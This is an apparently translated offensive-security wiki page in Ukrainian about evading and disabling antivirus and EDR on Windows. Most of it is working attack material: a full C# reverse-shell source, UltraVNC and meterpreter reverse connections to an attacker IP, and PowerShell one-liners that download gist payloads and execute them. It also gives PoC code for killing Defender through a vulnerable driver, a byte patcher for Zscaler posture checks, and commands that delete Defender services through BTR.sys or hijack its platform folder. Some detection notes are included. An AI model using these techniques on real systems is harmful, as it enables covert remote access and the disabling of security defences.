Це ще одна чудова доповідь від [@mariuszbit](https://twitter.com/mariuszbit) про багаторівневе ухилення.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Старі методи**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Перевірте, які частини Defender вважає шкідливими**

Можна скористатися [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), який **видалятиме частини бінарного файлу** , доки не **визначить, яку саме його частину Defender** вважає шкідливою, і покаже її вам.\
Інший інструмент, що робить **те саме, — це** [**avred**](https://github.com/dobin/avred); його можна скористатися у відкритому вебсервісі за [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Сервер Telnet**

До Windows 10 усі версії Windows постачалися із **сервером Telnet** , який можна було встановити (з правами адміністратора) так:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Налаштуйте його на **запуск** під час запуску системи та **запустіть** його зараз:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Змініть порт Telnet** (для прихованості) і вимкніть брандмауер:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Завантажте звідси: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (потрібні завантаження бінарних файлів, а не інсталятор)

**НА ХОСТІ**: запустіть _**winvnc.exe**_ і налаштуйте сервер:

- Увімкніть параметр _Disable TrayIcon_
- Задайте пароль у полі _VNC Password_
- Установіть пароль у _Пароль лише для перегляду_

Потім перемістіть бінарний файл _**winvnc.exe**_ і **щойно** створений файл _**UltraVNC.ini**_ на комп’ютер **жертви**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Зворотне підключення**

**Зловмисник** має **запустити на** своєму **комп’ютері** бінарний файл `vncviewer.exe -listen 5900`, щоб він був **готовий** прийняти зворотне **VNC-підключення**. Потім на **комп’ютері жертви**: запустіть службу winvnc командою `winvnc.exe -run` і виконайте `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**ПОПЕРЕДЖЕННЯ:** Щоб не привертати уваги, не можна робити кілька речей

- Не запускайте `winvnc`, якщо він уже працює, інакше з’явиться [спливаюче вікно](https://i.imgur.com/1SROTTl.png). Перевірте, чи він працює, командою `tasklist | findstr winvnc`
- Не запускайте `winvnc` без файлу `UltraVNC.ini` у тій самій папці, інакше відкриється [вікно налаштувань](https://i.imgur.com/rfMQWcf.png)
- Не запускайте `winvnc -h` для отримання довідки, інакше з’явиться [спливаюче вікно](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Завантажте звідси: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Усередині GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Тепер **запустіть слухач** командою `msfconsole -r file.rc` і **виконайте** **корисне навантаження XML** за допомогою:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Поточний захисник дуже швидко завершить процес.**

Про завдання MSBuild, завантажені з попередньо скомпільованої бібліотеки DLL .NET, а не скомпільовані вбудовано, див. [Попередньо скомпільовані завдання .NET для MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Компілюємо власну зворотну оболонку

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Перша зворотна оболонка на C#

Скомпілюйте його за допомогою:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Використовуйте її так:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Компілятор із використанням C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Автоматичне завантаження та виконання:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Список обфускаторів C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Приклад використання Python для створення інжекторів:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Інші інструменти

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Докладніше

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Використання власного вразливого драйвера (BYOVD) — знищення AV/EDR із режиму ядра

Storm-2603 скористалася невеликою консольною утилітою під назвою **Antivirus Terminator** , щоб вимкнути захист кінцевих пристроїв перед розгортанням програми-вимагача. Інструмент постачається з **власним уразливим, але підписаним драйвером** і зловживає ним, щоб виконувати привілейовані операції ядра, які не можуть заблокувати навіть антивірусні служби Protected-Process-Light (PPL).<sup>[[12]](#references)</sup>

Основні висновки
1. **Підписаний драйвер**: Файл, що записується на диск, — це `ServiceMouse.sys`, але двійковий файл є легітимно підписаним драйвером `AToolsKrnl64.sys` з «Набору інструментів для поглибленого аналізу системи» компанії Antiy Labs. Оскільки драйвер має дійсний підпис Microsoft, він завантажується навіть за ввімкненого примусового застосування підпису драйверів (DSE).
2. **Встановлення служби**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Перший рядок реєструє драйвер як **службу ядра** , а другий запускає її, завдяки чому `\\.\ServiceMouse` стає доступним із користувацького режиму.
3. **Коди IOCTL, доступні через драйвер**
   | Код IOCTL | Можливість                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Завершити довільний процес за PID (використовується для знищення служб Defender/EDR) |
   | `0x990000D0` | Видалити довільний файл із диска |
   | `0x990001D0` | Вивантажити драйвер і видалити службу |

   Мінімальний приклад концептуальної реалізації на C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Чому це працює**: BYOVD повністю обходить засоби захисту користувацького режиму; код, що виконується в ядрі, може відкривати *захищені* процеси, завершувати їх або втручатися в об’єкти ядра незалежно від PPL/PP, ELAM та інших функцій посилення захисту.

Виявлення / пом’якшення
•  Увімкніть список заблокованих вразливих драйверів Microsoft (`HVCI`, `Smart App Control`), щоб Windows відмовлялася завантажувати `AToolsKrnl64.sys`.
•  Відстежуйте створення нових служб *ядра* та налаштуйте сповіщення, якщо драйвер завантажується з каталогу, доступного для запису всім користувачам, або відсутній у списку дозволених.
•  Стежте за відкриттям дескрипторів користувацького режиму до спеціальних об’єктів пристроїв, після чого можуть надходити підозрілі виклики `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Обхід перевірок стану пристрою Zscaler Client Connector за допомогою модифікації двійкового файла на диску

**Client Connector** від Zscaler локально застосовує правила перевірки стану пристрою та використовує Windows RPC для передавання результатів іншим компонентам. Два слабкі конструктивні рішення дають змогу повністю обійти перевірки:

1. Оцінювання стану пристрою відбувається **повністю на клієнті** (на сервер надсилається логічне значення).
2. Внутрішні кінцеві точки RPC лише перевіряють, чи **підписаний Zscaler** виконуваний файл, що встановлює з’єднання (за допомогою `WinVerifyTrust`).<sup>[[11]](#references)</sup>

**Змінивши чотири підписані двійкові файли на диску** , можна нейтралізувати обидва механізми:

| Бінарний файл | Початкову логіку змінено | Результат |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Завжди повертає `1`, тому кожна перевірка проходить успішно |
| `ZSAService.exe` | Непрямий виклик `WinVerifyTrust` | Замінено на NOP ⇒ до каналів RPC може підключитися будь-який процес (навіть без цифрового підпису) |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Замінено на `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Перевірки цілісності тунелю | Обхід коротким замиканням |

Фрагмент мінімального патчера:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Після заміни оригінальних файлів і перезапуску стеку служб:

* **Усі** перевірки стану пристрою показують **зелений колір/відповідність вимогам**.
* Непідписані або змінені двійкові файли можуть відкривати кінцеві точки RPC іменованих каналів (наприклад, `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Скомпрометований хост отримує необмежений доступ до внутрішньої мережі, визначеної політиками Zscaler.

Цей приклад демонструє, як можна обійти рішення щодо довіри, що ухвалюються виключно на клієнті, і прості перевірки підпису, змінивши лише кілька байтів.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Зловживання довіреною функціональністю Microsoft Defender `BTR.sys`

Драйвер **видалення під час завантаження** у Defender є корисним контрприкладом класичному BYOVD. `BTR.sys` — це легітимний компонент Microsoft для усунення загроз, підписаний Microsoft, без помилок пошкодження пам’яті та інтерфейсу IOCTL; отримавши права адміністратора та `SeLoadDriverPrivilege`, зловмисник може натомість підробити його приватну транзакцію з усунення загроз і отримати передбачену функціональність для операцій із файлами та реєстром на рівні Ring 0. Це **механізм нейтралізації AV/EDR після компрометації системи, а не початкового доступу чи підвищення привілеїв**, а драйвер можна витягти з ресурсу `BOOTTIMETOOL` у власному файлі `MpEngine.dll` цільової системи, не імпортуючи помітний сторонній драйвер.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Підготовка одноразового драйвера

Зазвичай Defender скидає ресурс у файл із випадковою назвою `[a-z]{8}.sys` і реєструє однойменну службу ядра. `DriverEntry` читає значення `Args` служби, відкриває вказаний альтернативний потік даних NTFS (ADS), розшифровує та перевіряє список дій, записує дані зворотного зв’язку та після успішного виконання повертає `0xC0000056` (`STATUS_DELETE_PENDING`), щоб драйвер вивантажився, а не залишався резидентним. Підроблена служба має такі характерні значення.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Потік `:changelist` містить один зашифрований RC4 блок даних. У проаналізованих збірках використовується фіксований ключ завдовжки 256 байтів, тому шифрування не є межею авторизації. Коректний відкритий текст містить 24-байтовий глобальний заголовок (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC заголовка та ідентифікатор транзакції, сформований на основі корисного навантаження), за яким ідуть шлях зворотного зв’язку в UTF-16 із завершальним нульовим символом і будь-яка кількість елементів. Кожен елемент має 16-байтовий заголовок (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) і дані, специфічні для дії, що завершуються **рівно чотирма нульовими байтами**. Кожна область заголовка/даних окремо перевіряється за допомогою полінома CRC-32 `0xEDB88320`, початкового стану `0xFFFFFFFF` і **без фінального XOR** (`~CRC32`); стан CRC скидається для кожної області.<sup>[[36]](#references)[[37]](#references)</sup>

Прийняті ідентифікатори дій надають такі примітиви ядра.<sup>[[36]](#references)[[37]](#references)</sup>

| Ідентифікатор | Дані елемента | Результат |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Видалити файл, зокрема заблокований |
| 2 | `[UTF-16 path]` | Видалити порожній каталог |
| 3 | `[Flags][source][destination]` | Перемістити файл у вибраний зловмисником захищений шлях; порожнє призначення означає видалення |
| 4 | `[Flags][key path]` | Рекурсивно видалити розділ реєстру |
| 5 | `[Flags][key path + "\\" + value]` | Видалити значення реєстру |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Створити або оновити значення реєстру та створити відсутні шляхи до розділів |

Для дій 5 і 6 роздільником ключа/значення в переданих даних є **дві зворотні скісні риски поспіль**; шлях у звичному форматі не буде розділено правильно. Файл зворотного зв’язку здебільшого повторює запит, але перші чотири байти даних кожного елемента стають його результатом `NTSTATUS`. Для дій 1 і 2, у яких немає поля початкових прапорців, BTR зсуває шлях у чотири зарезервовані кінцеві байти, щоб звільнити місце для цього статусу.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Робочий процес `BTR_CLI` і вікно раннього завантаження

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) реалізує повний ланцюжок: видобуває `BTR.sys` із локального Defender, створює `<random>.sys:changelist` та потік зворотного зв’язку, серіалізує, обчислює контрольні суми й шифрує послідовність пов’язаних дій, безпосередньо створює розділ реєстру служби, а потім викликає `NtLoadDriver` для `-trigger now` або залишає її драйвером із типом запуску «системний» для `-trigger boot`. Підготовка через прямий запис до реєстру оминає звичайний шлях SCM `CreateServiceW` і тому **не** створює подію встановлення служби з ідентифікатором 7045. Артефакти, створені під час завантаження, згодом можна видалити за допомогою `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` непридатне, оскільки BTR виконує файлові операції з `DriverEntry` до того, як стек сховища та посилання `SystemRoot` будуть готові. Натомість `Start=1` у поєднанні з групою високого пріоритету `Boot Bus Extender` запускається на фазі 1: NTFS доступна, але багато драйверів безпеки із системним запуском і служб EDR у режимі користувача ще не ініціалізовано. Фільтри запуску під час завантаження, як-от `WdFilter`, уже можуть бути завантажені, але BTR здатен видалити їхні двійкові файли або конфігурацію служб до наступного запуску, а також видалити виконувані файли служб до їх запуску SCM. ELAM не усуває цю прогалину, оскільки BTR запускається після перевірки під час завантаження та має чинний підпис Microsoft.<sup>[[36]](#references)</sup>

Кілька дій виконуються в межах однієї транзакції. PoC додає на початок дію 1 для жорстко заданого шляху `\SystemRoot\Temp\BootClean.log`: BTR створює цей журнал, а потім обробляє власний запит на видалення та видаляє його перед вивантаженням. Це зменшує кількість доказів, а розміщення зворотного зв’язку в `<random>.sys:<random>.dat` дає змогу видалити разом і драйвер, і обидва потоки.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Кореляції для виявлення з високою достовірністю

Правила, що спираються лише на підписи, та список заблокованих вразливих драйверів Microsoft не захищають від зловживання передбаченими функціями BTR. Надавайте перевагу таким поведінковим кореляціям, водночас відрізняючи легітимне походження від Defender від запуску довільним засобом.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Створення `.sys:changelist` є невід’ємною частиною підготовки BTR. Потік ADS `.dat`, приєднаний до того самого `.sys`, викликає особливу підозру, оскільки легітимний Defender зазвичай розміщує дані зворотного зв’язку в `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 без System 7045:** зіставляйте безпосереднє створення `HKLM\SYSTEM\CurrentControlSet\Services\<random>` із вмістом `Args=...:changelist` і `Group=Boot Bus Extender`, якщо відповідної події встановлення SCM немає.
- **Sysmon 6 -> 23:** зіставляйте завантаження відомого драйвера BTR не з походження Defender із подальшим видаленням файлу, приписаним `System`/PID 4, особливо якщо йдеться про двійкові файли засобів безпеки.
- **Sysmon 11 -> 23:** створіть сповіщення про швидке створення й видалення `\SystemRoot\Temp\BootClean.log` процесом `System`/PID 4.
- Обмежуйте та перевіряйте призначення/увімкнення `SeLoadDriverPrivilege`; сам по собі підпис Microsoft не є достатньою підставою для довіри, якщо драйвер засобу безпеки підготовлено за допомогою `cmd.exe`, PowerShell або невідомого процесу.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Зловживання Protected Process Light (PPL) для втручання в роботу AV/EDR за допомогою LOLBIN

Protected Process Light (PPL) забезпечує ієрархію підписувачів/рівнів, за якої втручатися один в одного можуть лише процеси з таким самим або вищим рівнем захисту. З погляду атакувальника, якщо ви можете легітимно запустити двійковий файл із підтримкою PPL і контролювати його аргументи, то можете перетворити нешкідливу функціональність (наприклад, журналювання) на обмежений механізм запису з підтримкою PPL у захищені каталоги, що використовуються AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Що дає процесу змогу працювати як PPL
- Цільовий EXE (і всі завантажені DLL) мають бути підписані з використанням EKU, сумісного з PPL.
- Процес потрібно створити за допомогою CreateProcess із такими прапорцями: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Потрібно вказати сумісний рівень захисту, що відповідає підписувачу двійкового файлу (наприклад, `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` для підписувачів засобів захисту від зловмисного ПЗ або `PROTECTION_LEVEL_WINDOWS` для підписувачів Windows). Неправильний рівень призведе до помилки створення.

Також дивіться тут ширший вступ до PP/PPL і захисту LSASS:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Інструменти запуску
- Допоміжний засіб із відкритим кодом: CreateProcessAsPPL (вибирає рівень захисту та передає аргументи цільовому EXE):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Приклад використання:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Примітив LOLBIN: ClipUp.exe
- Підписаний системний виконуваний файл `C:\Windows\System32\ClipUp.exe` запускає власний екземпляр і приймає параметр для запису файлу журналу за шляхом, указаним викликачем.
- Якщо його запущено як процес PPL, файл записується з підтримкою PPL.
- ClipUp не може обробляти шляхи, що містять пробіли; використовуйте короткі шляхи формату 8.3, щоб указати на зазвичай захищені розташування.

Допоміжні засоби для коротких шляхів 8.3
- Переглянути короткі імена: виконайте `dir /x` у кожному батьківському каталозі.
- Отримати короткий шлях у cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Абстрактний ланцюжок експлуатації
1) Запустіть LOLBIN із підтримкою PPL (ClipUp) із параметром `CREATE_PROTECTED_PROCESS` за допомогою засобу запуску (наприклад, CreateProcessAsPPL).
2) Передайте аргумент шляху до журналу ClipUp, щоб примусово створити файл у захищеному каталозі антивірусу (наприклад, Defender Platform). За потреби використовуйте короткі імена 8.3.
3) Якщо антивірус зазвичай відкриває або блокує цільовий виконуваний файл під час роботи (наприклад, MsMpEng.exe), заплануйте запис під час завантаження системи, до запуску антивірусу, установивши службу автозапуску, яка надійно стартує раніше. Перевірте порядок завантаження за допомогою Process Monitor (журналювання завантаження).
4) Після перезавантаження запис із підтримкою PPL відбувається до того, як антивірус заблокує свої виконувані файли, пошкоджуючи цільовий файл і перешкоджаючи запуску.

Приклад виклику (шляхи приховано або скорочено з міркувань безпеки):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Примітки й обмеження
- Ви не можете контролювати вміст, який записує ClipUp, окрім місця розташування; цей примітив придатний для пошкодження, а не для точного впровадження вмісту.
- Щоб установити або запустити службу, потрібні права локального адміністратора/SYSTEM і період перезавантаження.
- Час має вирішальне значення: цільовий файл не повинен бути відкритим; запуск під час завантаження дає змогу уникнути блокування файлу.

Виявлення
- Створення процесу `ClipUp.exe` із незвичними аргументами, особливо якщо його запускають нестандартні батьківські процеси, під час завантаження системи.
- Нові служби, налаштовані на автозапуск підозрілих виконуваних файлів і такі, що стабільно запускаються раніше за Defender/антивірус. Перевіряйте створення або зміну служб перед збоями запуску Defender.
- Контроль цілісності файлів виконуваних файлів Defender і каталогів Platform; неочікуване створення або змінення файлів процесами з прапорцями захищеного процесу.
- Телеметрія ETW/EDR: шукайте процеси, створені з параметром `CREATE_PROTECTED_PROCESS`, і аномальне використання рівнів PPL процесами, що не належать до антивірусу.

Заходи протидії
- WDAC/Code Integrity: обмежте перелік підписаних двійкових файлів, які можуть запускатися як PPL, і допустимих батьківських процесів; блокуйте запуск ClipUp поза легітимними контекстами.
- Гігієна служб: обмежте створення та зміну служб з автоматичним запуском і відстежуйте маніпуляції порядком їх запуску.
- Переконайтеся, що захист від втручання в Defender і захист на ранньому етапі запуску ввімкнено; досліджуйте помилки запуску, які вказують на пошкодження двійкових файлів.
- Якщо це сумісно з вашим середовищем, розгляньте можливість вимкнення створення коротких імен 8.3 для томів, на яких розміщено засоби безпеки (ретельно перевірте це).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Втручання в Microsoft Defender через підміну символьного посилання на папку версії платформи

Windows Defender вибирає платформу для запуску, перелічуючи вкладені папки в:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Він вибирає вкладену папку з найвищим лексикографічним значенням рядка версії (наприклад, `4.18.25070.5-0`), а потім запускає звідти процеси служби Defender (відповідно оновлюючи шляхи служби та реєстру). Під час цього вибору враховуються записи каталогів, зокрема точки повторного аналізу каталогів (символьні посилання). Адміністратор може скористатися цим, щоб перенаправити Defender до шляху, доступного для запису зловмиснику, і виконати підміну DLL або порушити роботу служби.<sup>[[21]](#references)[[22]](#references)</sup>

Передумови
- Локальні права адміністратора (потрібні для створення каталогів/символьних посилань у папці Platform)
- Можливість перезавантажити комп’ютер або ініціювати повторний вибір платформи Defender (перезапуск служби під час завантаження)
- Потрібні лише вбудовані засоби (mklink)

Чому це працює
- Defender блокує запис у власні папки, але під час вибору платформи довіряє записам каталогів і вибирає версію з найвищим лексикографічним значенням, не перевіряючи, чи веде цільовий шлях до захищеного або надійного розташування.

Покрокова інструкція (приклад)
1) Підготуйте доступну для запису копію поточної папки платформи, наприклад `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Створіть у Platform символьне посилання на каталог із вищою версією, яке вказуватиме на вашу папку:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Ініціюйте вибір (рекомендовано перезавантажити комп’ютер):
```cmd
shutdown /r /t 0
```
4) Переконайтеся, що MsMpEng.exe (WinDefend) запущено з перенаправленого шляху:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Ви маєте побачити, що новий процес працює зі шляху `C:\TMP\AV\`, а конфігурація служби та реєстр містять це розташування.

Дії після експлуатації
- Підміна DLL/виконання коду: помістіть або замініть DLL, які Defender завантажує з каталогу програми, щоб виконати код у процесах Defender. Див. розділ вище: [Підміна DLL і проксіювання](#dll-sideloading--proxying).
- Зупинка/відмова в обслуговуванні служби: видаліть символічне посилання на версію, щоб під час наступного запуску налаштований шлях не розв’язувався й Defender не запускався:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
